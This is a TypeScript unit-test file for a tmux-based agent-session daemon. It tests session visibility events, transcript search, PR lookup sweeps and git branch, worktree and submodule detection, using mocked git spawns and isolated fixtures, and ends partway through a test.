import {
  describe,
  it,
  expect,
  spyOn,
  afterAll,
  afterEach,
  beforeEach,
  mock,
} from "bun:test";
import { join as joinPath } from "path";
import { tmpdir as osTmpdir } from "os";

/**
 * Redirect CCMUX_HOME before anything imports `lib/config`, whose
 * STATE_FILE is frozen at module load.
 *
 * `handleActivePaneNotification` reaches `AttentionTracker.save()`, which
 * writes state.json. Running this file ALONE therefore rewrote the
 * developer's real ~/.config/ccmux/state.json; a full `bun test` only
 * escaped it because another test file happens to set CCMUX_HOME
 * process-wide first, which is accidental and order-dependent. AGENTS.md
 * documents single-file runs as normal, so this file protects itself.
 *
 * The env var alone is not enough — `import` statements are hoisted, so
 * `lib/config` has already frozen STATE_FILE by the time this line runs.
 * The module mock is what actually redirects it, matching
 * `index.no-hooks.test.ts`; the env var covers the paths that re-read
 * CCMUX_HOME at call time.
 */
const serverTestHome = joinPath(
  osTmpdir(),
  `ccmux-server-test-${process.pid}-${Date.now()}-${Math.random().toString(16).slice(2)}`,
);
process.env.CCMUX_HOME = serverTestHome;

const actualCcmuxConfig = await import("../lib/config");
mock.module("../lib/config", () => ({
  ...actualCcmuxConfig,
  STATE_FILE: joinPath(serverTestHome, "state.json"),
}));
import {
  cachedOpenPR,
  DaemonServer,
  rejectCrossOriginBrowser,
  rejectNonLoopbackHost,
  invocationEventToSSE,
} from "./server";
import type { InvocationRecord } from "./invocation-manager";
import { RepoFactsCache } from "./repo-facts";
import type { PRListResponse } from "./pr-list";
import type { IssueListResponse } from "./issue-list";
import { SessionManager } from "./sessions";
import type { SessionEvent } from "./sessions";
import type { SSEEvent, DaemonHealth } from "../types";
import { BUILTIN_AGENTS, type AgentDef } from "../lib/agents";
import { BUILD_IDENTITY, type PublishedBuild } from "../lib/build-identity";
import type { SpawnableAgent } from "../lib/spawnable-agents";
import type { Session, TmuxPane, EnrichedSession } from "../types/session";
import { AttentionTracker } from "./attention-tracker";
import { InvocationManager } from "./invocation-manager";
import { InvocationRegistry } from "./invokers/registry";
import { stubInvoker } from "./invokers/test-helpers";
import type { HookAdapter } from "./hook-adapter";
import { PRResolver } from "./pr-resolver";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  symlinkSync,
  writeFileSync,
  rmSync,
} from "fs";
import { createWorktree } from "./worktree-create";
import * as preferences from "../lib/preferences";
import { runGit } from "./worktree-git";
import * as worktreeList from "./worktree-list";
import { homedir, tmpdir } from "os";
import { join } from "path";
import { resolvedHomeDir } from "../lib/config";
import type { sendLiteralToPane, sendPromptToPane } from "./pane-io";
import { MAX_SPAWN_PROMPT_BYTES } from "./spawn-command";

/**
 * Access private methods/fields on DaemonServer for unit testing.
 * Avoids starting the HTTP server (no port binding needed).
 */
type ServerInternals = {
  /** Stubbed to stand in for a daemon whose binary was uninstalled. */
  publishedBuild: () => PublishedBuild;
  sessionEventToSSE(event: SessionEvent): Promise<SSEEvent | null>;
  enrichSession(session: Session): Promise<EnrichedSession>;
  sweepBranchPRs(): void;
  prResolver: PRResolver;
  sweepOffset: number;
  /** Exposed so a test can expire git facts the way the TTL does. */
  gitInfoCache: Map<string, unknown>;
  /** The display read of a cwd's git facts (cached, timeout-tolerant). */
  getGitInfo(cwd: string): Promise<{ mainRepoRoot: string | null }>;
  /** The one git spawn behind both reads, so a test can hang it. */
  readGitInfo(cwd: string, signal: AbortSignal): Promise<unknown>;
  gitInfoTimeoutMs: number;
  /** Same, for the open-PR cache: its entries hold the in-flight promise as
   *  well as the settled answer, so a test can watch a concurrent miss join
   *  rather than start a second call. */
  prListCache: {
    entries: Map<
      string,
      { answer: Promise<unknown>; done: { at: number; result: unknown } | null }
    >;
  };
  onBranchPRsChanged(cwd: string, branch: string): Promise<void>;
  visibleSessions: Set<string>;
  /** Exposed so a test can read what was last put on the wire for a session,
   *  which is the invariant the three writers of this map all keep. */
  lastPaneSummary: Map<string, string | null>;
  lastSidebarState: {
    selectedSessionId: string | null;
    selectedHeaderKey: string | null;
    scrollTop?: number;
  };
  handleGetSessions(
    url: URL,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleSearch(url: URL, headers: Record<string, string>): Promise<Response>;
  handleHealth(headers: Record<string, string>): Response;
  handleRestartSession(
    sessionId: string,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleKillSession(
    sessionId: string,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleKillAllSessions(headers: Record<string, string>): Response;
  handleSendToSession(
    sessionId: string,
    req: Request,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleScreenSession(
    sessionId: string,
    url: URL,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleActivePaneNotification(
    req: Request,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleSidebarStateUpdate(
    req: Request,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleSpawn(req: Request, headers: Record<string, string>): Promise<Response>;
  handleInvoke(
    req: Request,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleInvokeCancel(
    invocationId: string,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleInvocationResult(
    invocationId: string,
    headers: Record<string, string>,
  ): Promise<Response>;
  resolveSession(id: string): Session | undefined;
  lastActivePaneId: string | null;
  handleNotificationActionRequest(
    req: Request,
    headers: Record<string, string>,
  ): Promise<Response>;
  handleSSE(): Response;
  invocationManager: InvocationManager;
  handleRequest(req: Request): Promise<Response>;
  getServerSocketPath(): Promise<string | null>;
  notePaneScanFailure(message: string): void;
  broadcastEvent(event: SSEEvent): void;
  sseClients: Map<
    string,
    { id: string; controller: { enqueue(data: string): void } }
  >;
  /** Stubbable for S4's $HOME-boundary tests; see project-derivation.ts's
   *  identical `DeriveProjectOptions.homeDir` for why a plain field. */
  homeDir: string;
};

function createServer(
  manager?: SessionManager,
  paneCache?: Map<string, TmuxPane>,
  tracker?: AttentionTracker,
  getHookAdapter?: (name: string) => HookAdapter | null,
  agentLookup?: (name: string) => AgentDef | undefined,
  paneSendDeps: {
    sendLiteralToPane: typeof sendLiteralToPane;
    sendPromptToPane: typeof sendPromptToPane;
  } = {
    sendLiteralToPane: mock(async () => true),
    sendPromptToPane: mock(async () => true),
  },
  runNotificationAction?: ConstructorParameters<typeof DaemonServer>[7],
  getScanHealth?: ConstructorParameters<typeof DaemonServer>[9],
) {
  const mgr = manager ?? new SessionManager();
  const cache = paneCache ?? new Map<string, TmuxPane>();
  const attn = tracker ?? new AttentionTracker(5_000);
  const invocationManager = new InvocationManager(
    mgr,
    new InvocationRegistry(
      stubInvoker("claude-interactive"),
      stubInvoker("subprocess"),
    ),
  );
  const resolveHookAdapter = getHookAdapter ?? ((_name: string) => null);
  const resolveAgent =
    agentLookup ??
    ((agentType: string) => BUILTIN_AGENTS.find((a) => a.name === agentType));
  const server = new DaemonServer(
    mgr,
    () => cache,
    resolveAgent,
    attn,
    invocationManager,
    resolveHookAdapter,
    paneSendDeps,
    runNotificationAction ?? null,
    null,
    getScanHealth,
  );
  return {
    manager: mgr,
    server,
    tracker: attn,
    internals: server as unknown as ServerInternals,
  };
}

/**
 * Environment for the real-git fixtures below, hermetic in both directions.
 *
 * Identity is supplied explicitly because a CI runner has none in any config
 * scope and refuses git's implicit fallback ("no email was given and
 * auto-detection is disabled"), while a developer machine infers one and
 * commits happily. A fixture that inherits the ambient identity therefore
 * passes locally and fails on CI, and it fails *late*: the empty commit
 * leaves HEAD unborn, `worktree add` builds an unborn worktree, and
 * `readGitInfo`'s exit-code guard correctly reports no git facts — so the
 * breakage surfaces as a null `mainRepoRoot` several steps from its cause.
 *
 * Both config scopes are neutered in the other direction, so a developer's
 * own settings (`commit.gpgsign`, hooks, templates) can't reach in either.
 */
const GIT_FIXTURE_ENV: Record<string, string> = {
  ...(process.env as Record<string, string>),
  GIT_CONFIG_GLOBAL: "/dev/null",
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_AUTHOR_NAME: "ccmux test",
  GIT_AUTHOR_EMAIL: "test@ccmux.invalid",
  GIT_COMMITTER_NAME: "ccmux test",
  GIT_COMMITTER_EMAIL: "test@ccmux.invalid",
};

/**
 * Run one git setup command for a real-git fixture, throwing on a non-zero
 * exit. Every fixture command goes through this so a broken setup fails at
 * the step that broke, naming git's own error, instead of surviving to a
 * later assertion that reports a misleading value.
 */
function runFixtureGit(cwd: string, ...args: string[]): void {
  const proc = Bun.spawnSync(["git", "-C", cwd, ...args], {
    env: GIT_FIXTURE_ENV,
    stdout: "pipe",
    stderr: "pipe",
  });
  if (proc.exitCode !== 0) {
    throw new Error(
      `fixture setup failed: git ${args.join(" ")} exited ${proc.exitCode}: ${proc.stderr.toString().trim()}`,
    );
  }
}

/**
 * A git read that never answers. Like the real one, it lets go once the
 * lookup's deadline aborts it, a moment after rather than in the same tick.
 */
function unansweredRead(signal: AbortSignal): Promise<never> {
  return new Promise((_, reject) => {
    signal.addEventListener(
      "abort",
      () => setTimeout(() => reject(new Error("git read aborted")), 0),
      { once: true },
    );
  });
}

function fakePane(overrides: Partial<TmuxPane> = {}): TmuxPane {
  return {
    paneId: "%1",
    panePid: 1000,
    sessionName: "main",
    windowIndex: 0,
    paneIndex: 0,
    target: "main:0.0",
    tty: null,
    startTime: null,
    windowActivity: null,
    paneTitle: null,
    currentCommand: null,
    currentPath: null,
    ...overrides,
  };
}

/** Build a minimal Session object for event testing (bypasses SessionManager listeners). */
function fakeSession(id: string, tmuxPane: string | null = null): Session {
  return {
    id,
    agentType: "claude",
    trackingMode: "native",
    nativeSessionId: id,
    project: "proj",
    cwd: "/Users/test/proj",
    logPath: `/Users/test/.claude/projects/-Users-test-proj/${id}.jsonl`,
    status: "idle",
    attentionType: null,
    pendingTool: null,
    inPlanMode: false,
    tmuxPane,
    updatedAt: new Date(),
    lastActivityAt: null,
    lastUserInputAt: null,
    subagents: [],
    gitBranch: null,
    version: null,
    pid: null,
    statusChangedAt: null,
    attentionGeneration: 0,
    previousStatus: null,
    attentionState: null,
    lastSeenAt: null,
    lastPrompt: null,
    prompts: [],
  };
}

/**
 * Stub `Bun.spawn` for the enrichment path's `git rev-parse`, recording every
 * git argv so spawn merging / coalescing is observable. Non-git spawns (the PR
 * resolver's background `gh`) are answered but not recorded. `delayMs` keeps
 * the call in flight long enough for concurrent callers to pile up; `throws`
 * simulates a missing git binary.
 */
function stubGitSpawn(options: {
  stdout?: string;
  exitCode?: number;
  delayMs?: number;
  throws?: boolean;
}) {
  const original = Bun.spawn;
  const argv: string[][] = [];
  Bun.spawn = ((spawned: string[]) => {
    const isGit = spawned[0] === "git";
    if (isGit) {
      argv.push(spawned);
      if (options.throws) throw new Error("spawn git ENOENT");
    }
    const code = isGit ? (options.exitCode ?? 0) : 0;
    const out = isGit ? (options.stdout ?? "") : "";
    return {
      exited: options.delayMs
        ? Bun.sleep(options.delayMs).then(() => code)
        : Promise.resolve(code),
      stdout: new Blob([out]).stream(),
      stderr: new Blob([""]).stream(),
    };
  }) as unknown as typeof Bun.spawn;
  return { argv, restore: () => (Bun.spawn = original) };
}

describe("DaemonServer", () => {
  describe("sessionEventToSSE visibility tracking", () => {
    it("emits session_created for a paneless NATIVE session (visibly unbound)", async () => {
      const { internals } = createServer();

      const result = await internals.sessionEventToSSE({
        type: "created",
        session: fakeSession("s1"),
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_created");
      expect(internals.visibleSessions.has("s1")).toBe(true);
    });

    it("suppresses created events for pane-tracked sessions until a pane is assigned", async () => {
      const { internals } = createServer();

      const result = await internals.sessionEventToSSE({
        type: "created",
        session: { ...fakeSession("s1"), trackingMode: "pane", logPath: null },
      });

      expect(result).toBeNull();
    });

    it("should emit session_created for a background session (paneless but visible)", async () => {
      const { internals } = createServer();

      const result = await internals.sessionEventToSSE({
        type: "created",
        session: { ...fakeSession("sup1"), trackingMode: "background" },
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_created");
      expect(internals.visibleSessions.has("sup1")).toBe(true);
    });

    it("should keep a background session visible on a paneless updated (no demotion)", async () => {
      const { internals } = createServer();
      internals.visibleSessions.add("sup1");

      const result = await internals.sessionEventToSSE({
        type: "updated",
        // tmuxPane=null: a native session here would be demoted to
        // session_removed, but background stays visible.
        session: { ...fakeSession("sup1"), trackingMode: "background" },
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_updated");
      expect(internals.visibleSessions.has("sup1")).toBe(true);
    });

    it("should promote updated with pane to session_created when not yet visible", async () => {
      const { internals } = createServer();

      const result = await internals.sessionEventToSSE({
        type: "updated",
        session: fakeSession("s1", "%1"),
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_created");
      expect(internals.visibleSessions.has("s1")).toBe(true);
    });

    it("should emit session_updated for already visible session with pane", async () => {
      const { internals } = createServer();
      internals.visibleSessions.add("s1");

      const result = await internals.sessionEventToSSE({
        type: "updated",
        session: fakeSession("s1", "%1"),
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_updated");
    });

    it("keeps a NATIVE session visible when it loses its pane (unbound, not gone)", async () => {
      const { internals } = createServer();
      internals.visibleSessions.add("s1");

      const result = await internals.sessionEventToSSE({
        type: "updated",
        session: fakeSession("s1"), // tmuxPane=null, transcript-backed
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_updated");
      expect(internals.visibleSessions.has("s1")).toBe(true);
    });

    it("demotes a pane-tracked session that loses its pane", async () => {
      const { internals } = createServer();
      internals.visibleSessions.add("s1");

      const result = await internals.sessionEventToSSE({
        type: "updated",
        session: { ...fakeSession("s1"), trackingMode: "pane", logPath: null },
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_removed");
      expect(internals.visibleSessions.has("s1")).toBe(false);
    });

    it("suppresses updated events for a paneless pane-tracked session never visible", async () => {
      const { internals } = createServer();

      const result = await internals.sessionEventToSSE({
        type: "updated",
        session: { ...fakeSession("s1"), trackingMode: "pane", logPath: null },
      });

      expect(result).toBeNull();
    });

    it("should emit session_removed for visible session on removed event", async () => {
      const { internals } = createServer();
      internals.visibleSessions.add("s1");

      const result = await internals.sessionEventToSSE({
        type: "removed",
        sessionId: "s1",
      });

      expect(result).not.toBeNull();
      expect(result!.type).toBe("session_removed");
      expect(internals.visibleSessions.has("s1")).toBe(false);
    });

    it("should suppress removed event for non-visible session", async () => {
      const { internals } = createServer();

      const result = await internals.sessionEventToSSE({
        type: "removed",
        sessionId: "s1",
      });

      expect(result).toBeNull();
    });
  });

  describe("handleGetSessions", () => {
    it("should filter paneless sessions by default", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.createSession(
        "s2",
        "/Users/test/.claude/projects/-Users-test-proj/s2.jsonl",
      );
      manager.setTmuxPane("s1", "%1");
      // A pane-tracked session that lost its pane (no transcript to show)
      // is the one shape that stays hidden by default.
      manager.createPaneTrackedSession({
        agentType: "codex",
        paneId: "%9",
        cwd: "/Users/test/proj",
        pid: 42,
      });
      manager.setTmuxPane("codex_pane9", null);

      const url = new URL("http://localhost/sessions");
      const response = await internals.handleGetSessions(url, {});
      const data = (await response.json()) as { sessions: { id: string }[] };

      // Both NATIVE sessions are visible — s2 as a visibly UNBOUND row
      // — while the paneless pane-tracked one is not.
      expect(data.sessions.map((s) => s.id).sort()).toEqual(["s1", "s2"]);
    });

    it("should return all sessions with ?all=true", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.createSession(
        "s2",
        "/Users/test/.claude/projects/-Users-test-proj/s2.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const url = new URL("http://localhost/sessions?all=true");
      const response = await internals.handleGetSessions(url, {});
      const data = (await response.json()) as { sessions: { id: string }[] };

      expect(data.sessions).toHaveLength(2);
    });

    it("surfaces background (paneless) sessions by default (no ?all=true)", async () => {
      const { manager, internals } = createServer();
      manager.createBackgroundSession({
        daemonShort: "sup1",
        pid: 1,
        cwd: "/Users/test/proj",
        logPath: null,
        version: null,
        status: "working",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });

      const url = new URL("http://localhost/sessions");
      const response = await internals.handleGetSessions(url, {});
      const data = (await response.json()) as {
        sessions: { id: string; trackingMode: string }[];
      };

      expect(data.sessions).toHaveLength(1);
      expect(data.sessions[0].id).toBe("sup1");
      expect(data.sessions[0].trackingMode).toBe("background");
    });
  });

  describe("handleSearch", () => {
    const searchDir = mkdtempSync(join(tmpdir(), "ccmux-server-search-"));
    afterAll(() => rmSync(searchDir, { recursive: true, force: true }));

    function claudeLog(id: string, ...userTexts: string[]): string {
      const logPath = join(searchDir, `${id}.jsonl`);
      const lines = userTexts.map((text, i) => ({
        type: "user",
        uuid: `${id}-u${i}`,
        parentUuid: null,
        timestamp: `2024-01-01T12:0${i}:00Z`,
        message: { role: "user", content: text },
      }));
      writeFileSync(
        logPath,
        lines.map((l) => JSON.stringify(l)).join("\n") + "\n",
      );
      return logPath;
    }

    it("returns per-session snippets from transcript fixtures", async () => {
      const { manager, internals } = createServer();
      const matchLog = claudeLog("hit", "wire up the invoke pipeline");
      const missLog = claudeLog("miss", "totally unrelated content");
      manager.createSession("hit", matchLog);
      manager.createSession("miss", missLog);

      const url = new URL("http://localhost/search?q=invoke%20pipeline");
      const response = await internals.handleSearch(url, {});
      expect(response.status).toBe(200);
      const data = (await response.json()) as {
        query: string;
        results: {
          sessionId: string;
          matches: { role: string; snippet: string }[];
        }[];
      };

      expect(data.query).toBe("invoke pipeline");
      expect(data.results).toHaveLength(1);
      expect(data.results[0].sessionId).toBe("hit");
      expect(data.results[0].matches[0].role).toBe("user");
      expect(data.results[0].matches[0].snippet).toContain("invoke pipeline");
    });

    it("400s on a query shorter than the minimum", async () => {
      const { internals } = createServer();
      const response = await internals.handleSearch(
        new URL("http://localhost/search?q=a"),
        {},
      );
      expect(response.status).toBe(400);
      const data = (await response.json()) as { error: string };
      expect(data.error).toBe("query too short");
    });

    it("omits sessions whose agent has no parseable transcript", async () => {
      const { manager, internals } = createServer();
      // A gemini pane session is visible (has a pane) but unsupported by the
      // transcript searcher, so it never appears in results.
      manager.createPaneTrackedSession({
        agentType: "gemini",
        paneId: "%7",
        cwd: "/Users/test/proj",
        pid: 7,
      });
      manager.setLogPath("gemini_pane7", claudeLog("gem", "invoke pipeline"));

      const url = new URL("http://localhost/search?q=invoke%20pipeline");
      const response = await internals.handleSearch(url, {});
      const data = (await response.json()) as { results: unknown[] };
      expect(data.results).toHaveLength(0);
    });
  });

  describe("sweepBranchPRs", () => {
    it("touches visible sessions' PR keys only", () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "vis",
        "/Users/test/.claude/projects/-Users-test-proj/vis.jsonl",
      );
      // Paneless pane-tracked session: the one shape the sweep skips.
      manager.createPaneTrackedSession({
        agentType: "codex",
        paneId: "%9",
        cwd: "/Users/test/other",
        pid: 42,
      });
      manager.setTmuxPane("codex_pane9", null);
      internals.visibleSessions.add("vis");
      // No cached branch for this cwd, so the key falls back to the
      // log-derived one.
      manager.updateSession("vis", { gitBranch: "feat/from-log" });

      const seen: Array<[string | null, string | null]> = [];
      const spy = spyOn(internals.prResolver, "get").mockImplementation(
        (cwd: string | null, branch: string | null) => {
          seen.push([cwd, branch]);
          return null;
        },
      );

      internals.sweepBranchPRs();

      expect(seen).toEqual([["/Users/test/proj", "feat/from-log"]]);
      spy.mockRestore();
    });

    it("never spawns git, even against a cold cache", () => {
      const { manager, internals } = createServer();
      // Installed before the session exists: creating one emits a `change`
      // event the server enriches on its own, which would otherwise prime the
      // cache off-camera.
      const git = stubGitSpawn({
        stdout: "feat/x\n/repo\n/repo/.git\n/repo/.git\n",
      });

      try {
        manager.createSession(
          "vis",
          "/Users/test/.claude/projects/-Users-test-proj/vis.jsonl",
        );
        internals.visibleSessions.add("vis");
        git.argv.length = 0;

        internals.sweepBranchPRs();

        // The sweep needs a PR key, not a fresh git read, so it reads the
        // cache (here: empty) and falls back to the log-derived branch.
        expect(git.argv).toEqual([]);
      } finally {
        git.restore();
      }
    });

    it("keys the PR lookup off the cached branch when one is warm", async () => {
      const { manager, internals } = createServer();
      const git = stubGitSpawn({
        stdout: "feat/live\n/repo\n/repo/.git\n/repo/.git\n",
      });

      try {
        manager.createSession(
          "vis",
          "/Users/test/.claude/projects/-Users-test-proj/vis.jsonl",
        );
        internals.visibleSessions.add("vis");
        // Prime the cache the way the SSE init does.
        await internals.enrichSession(manager.getSession("vis")!);

        const seen: Array<string | null> = [];
        const spy = spyOn(internals.prResolver, "get").mockImplementation(
          (_cwd: string | null, branch: string | null) => {
            seen.push(branch);
            return null;
          },
        );

        internals.sweepBranchPRs();

        expect(seen).toEqual(["feat/live"]);
        spy.mockRestore();
      } finally {
        git.restore();
      }
    });

    it("gives every key a refresh attempt within `len` sweeps under the resolver's concurrency cap", async () => {
      const { manager, internals } = createServer();
      const KEY_COUNT = 10; // > the resolver's MAX_CONCURRENT_REFRESHES (4)

      for (let i = 0; i < KEY_COUNT; i++) {
        manager.createSession(
          `s${i}`,
          `/Users/test/.claude/projects/-Users-test-proj${i}/s${i}.jsonl`,
        );
        manager.updateSession(`s${i}`, { gitBranch: `feat/${i}` });
        internals.visibleSessions.add(`s${i}`);
      }

      const attempted = new Set<string>();
      // Real PRResolver (not a hand-rolled stand-in) so its actual
      // MAX_CONCURRENT_REFRESHES=4 cap is what's under test. Each lookup
      // resolves on its own microtask, mirroring the real world where gh
      // calls settle well inside the sweep interval and free their slot
      // before the next sweep runs.
      internals.prResolver = new PRResolver({
        lookup: async (cwd, branch) => {
          attempted.add(`${cwd}\0${branch}`);
          return null;
        },
      });

      // Rotation scheme: sweepOffset advances by exactly one session per
      // sweep, so every session becomes the iteration's starting position
      // (and therefore first in line for the cap's slots) exactly once
      // every `len` sweeps. That guarantees every key gets at least one
      // refresh attempt within `len` sweeps in the worst case, so KEY_COUNT
      // sweeps is a sound (if pessimistic) bound to assert against.
      for (let sweep = 0; sweep < KEY_COUNT; sweep++) {
        internals.sweepBranchPRs();
        // Let each sweep's refresh promises settle (and free their inflight
        // slots) before the next sweep starts, same as the real interval
        // spacing gh calls out from sweeps.
        await Bun.sleep(0);
      }

      const expectedKeys = new Set(
        Array.from(
          { length: KEY_COUNT },
          (_, i) => `/Users/test/proj${i}\0feat/${i}`,
        ),
      );
      expect(attempted).toEqual(expectedKeys);
    });
  });

  describe("onBranchPRsChanged", () => {
    it("skips sessions whose cwd cannot match before enriching", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "match",
        "/Users/test/.claude/projects/-Users-test-proj/match.jsonl",
      );
      manager.createSession(
        "other",
        "/Users/test/.claude/projects/-Users-test-elsewhere/other.jsonl",
      );
      internals.visibleSessions.add("match");
      internals.visibleSessions.add("other");

      const seen: string[] = [];
      const spy = spyOn(
        internals as unknown as { enrichSession: (s: Session) => unknown },
        "enrichSession",
      ).mockImplementation((s: Session) => {
        seen.push(s.id);
        return Promise.resolve({} as EnrichedSession);
      });

      await internals.onBranchPRsChanged("/Users/test/proj", "feat/x");

      // Only the cwd-matching session pays for an enrich; the changed-key
      // handler fires once per key, so this filter is what keeps a cold
      // cache from going sessions × keys.
      expect(seen).toEqual(["match"]);
      spy.mockRestore();
    });

    it("drops a session removed during the enrich await", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "match",
        "/Users/test/.claude/projects/-Users-test-proj/match.jsonl",
      );
      internals.visibleSessions.add("match");

      const events: SSEEvent[] = [];
      internals.broadcastEvent = (event: SSEEvent) => {
        events.push(event);
      };
      // The manager's own created-event fan-out is async and already runs this
      // session through `recordBroadcast`. Drain it, then clear both, so what
      // the assertions see is about this handler alone.
      await Bun.sleep(50);
      events.length = 0;
      internals.lastPaneSummary.delete("match");

      // The removal lands inside the await, exactly where the pre-await
      // visibility check cannot see it.
      const spy = spyOn(
        internals as unknown as { enrichSession: (s: Session) => unknown },
        "enrichSession",
      ).mockImplementation((s: Session) => {
        internals.visibleSessions.delete(s.id);
        return Promise.resolve({
          id: s.id,
          gitBranch: "feat/x",
          summary: "Wire up the summary column",
        } as unknown as EnrichedSession);
      });

      await internals.onBranchPRsChanged("/Users/test/proj", "feat/x");

      // No announcement for a session that is already gone, and no map entry
      // for it either: the sync iterates visible sessions only, so nothing
      // would ever reap it.
      expect(events).toEqual([]);
      expect(internals.lastPaneSummary.has("match")).toBe(false);
      spy.mockRestore();
    });
  });

  describe("enrichSession", () => {
    it("should set paneCwd from pane cache currentPath", async () => {
      const paneCache = new Map<string, TmuxPane>();
      paneCache.set("%1", fakePane({ currentPath: "/Users/test/other-dir" }));
      const { internals } = createServer(undefined, paneCache);

      const enriched = await internals.enrichSession(fakeSession("s1", "%1"));

      expect(enriched.paneCwd).toBe("/Users/test/other-dir");
    });

    it("should set paneCwd to null when pane has no currentPath", async () => {
      const paneCache = new Map<string, TmuxPane>();
      paneCache.set("%1", fakePane());
      const { internals } = createServer(undefined, paneCache);

      const enriched = await internals.enrichSession(fakeSession("s1", "%1"));

      expect(enriched.paneCwd).toBeNull();
    });

    it("should set paneCwd to null when session has no pane", async () => {
      const { internals } = createServer();

      const enriched = await internals.enrichSession(fakeSession("s1"));

      expect(enriched.paneCwd).toBeNull();
    });

    it("ships the normalized summary beside the raw pane title", async () => {
      // Clients render `summary`; the daemon owns the per-agent rule, and the
      // raw title rides along for `ccmux show --json`.
      const paneCache = new Map<string, TmuxPane>();
      paneCache.set(
        "%1",
        fakePane({ paneTitle: "✳ Wire up the summary column" }),
      );
      const { internals } = createServer(undefined, paneCache);
      const session = fakeSession("s1", "%1");
      session.agentType = "claude";

      const enriched = await internals.enrichSession(session);

      expect(enriched.summary).toBe("Wire up the summary column");
      expect(enriched.paneTitle).toBe("✳ Wire up the summary column");
    });

    it("ships a null summary for an agent with no rule", async () => {
      const paneCache = new Map<string, TmuxPane>();
      paneCache.set("%1", fakePane({ paneTitle: "probe-codex-x7" }));
      const { internals } = createServer(undefined, paneCache);
      const session = fakeSession("s1", "%1");
      session.agentType = "codex";

      const enriched = await internals.enrichSession(session);

      expect(enriched.summary).toBeNull();
      expect(enriched.paneTitle).toBe("probe-codex-x7");
    });

    it("reads omp's pre-first-turn title against the PANE cwd", async () => {
      // The pane's cwd is where the agent really is; `cwd` is the log-derived
      // fallback, which can lag a `cd`.
      const paneCache = new Map<string, TmuxPane>();
      paneCache.set(
        "%1",
        fakePane({ paneTitle: "π > live-dir", currentPath: "/tmp/live-dir" }),
      );
      const { internals } = createServer(undefined, paneCache);
      const session = fakeSession("s1", "%1");
      session.agentType = "omp";
      session.cwd = "/tmp/stale-dir";

      const enriched = await internals.enrichSession(session);

      expect(enriched.summary).toBeNull();
    });

    it("should fall back to session.gitBranch when live git returns null", async () => {
      const { internals } = createServer();
      const session = fakeSession("s1");
      // cwd doesn't exist so git lookup returns null
      session.cwd = "/nonexistent/path";
      session.gitBranch = "feature/from-log";

      const enriched = await internals.enrichSession(session);

      expect(enriched.gitBranch).toBe("feature/from-log");
    });

    it("should return null gitBranch when both live git and session are null", async () => {
      const { internals } = createServer();
      const session = fakeSession("s1");
      session.cwd = "/nonexistent/path";
      session.gitBranch = null;

      const enriched = await internals.enrichSession(session);

      expect(enriched.gitBranch).toBeNull();
    });

    it("resolves branch, worktree and main repo root from a single git spawn", async () => {
      const { internals } = createServer();
      const git = stubGitSpawn({
        stdout: "feat/x\n/trees/wt\n/repo/.git/worktrees/wt\n/repo/.git\n",
      });

      try {
        const enriched = await internals.enrichSession(fakeSession("s1"));

        expect(enriched.gitBranch).toBe("feat/x");
        expect(enriched.isWorktree).toBe(true);
        expect(enriched.mainRepoRoot).toBe("/repo");
        expect(enriched.worktreeRoot).toBe("/trees/wt");
        expect(git.argv).toEqual([
          [
            "git",
            "-C",
            "/Users/test/proj",
            "rev-parse",
            "--path-format=absolute",
            "--abbrev-ref",
            "HEAD",
            "--show-toplevel",
            "--git-dir",
            "--git-common-dir",
          ],
        ]);
      } finally {
        git.restore();
      }
    });

    it("does not call a repo under a `worktrees/` directory a worktree", async () => {
      // The old detection was a `/worktrees/` substring test on --git-dir,
      // which any repo living under a directory of that name tripped.
      const { internals } = createServer();
      const git = stubGitSpawn({
        stdout:
          "main\n/src/worktrees/app\n/src/worktrees/app/.git\n/src/worktrees/app/.git\n",
      });

      try {
        const enriched = await internals.enrichSession(fakeSession("s1"));

        expect(enriched.isWorktree).toBe(false);
        expect(enriched.mainRepoRoot).toBe("/src/worktrees/app");
      } finally {
        git.restore();
      }
    });

    it("resolves relative git dirs against the cwd before comparing them", async () => {
      // Real fixture from a plain checkout's subdirectory: git prints an
      // absolute --git-dir but a cwd-relative --git-common-dir, so comparing
      // the raw strings would report this as a worktree.
      const { internals } = createServer();
      const git = stubGitSpawn({
        stdout: "main\n/Users/test/proj\n/Users/test/proj/.git\n../.git\n",
      });
      const session = fakeSession("s1");
      session.cwd = "/Users/test/proj/src";

      try {
        const enriched = await internals.enrichSession(session);

        expect(enriched.isWorktree).toBe(false);
        expect(enriched.mainRepoRoot).toBe("/Users/test/proj");
      } finally {
        git.restore();
      }
    });

    it("treats a submodule's `.git` file gitdir as its own checkout, not a worktree", async () => {
      const { internals } = createServer();
      const git = stubGitSpawn({
        stdout:
          "main\n/super/sub\n/super/.git/modules/sub\n/super/.git/modules/sub\n",
      });

      try {
        const enriched = await internals.enrichSession(fakeSession("s1"));

        expect(enriched.isWorktree).toBe(false);
        // The common dir is the module dir, not a checkout's `.git`, but
        // this is not a worktree, so mainRepoRoot falls back to
        // --show-toplevel (S5), which is the submodule's own checkout root.
        expect(enriched.mainRepoRoot).toBe("/super/sub");
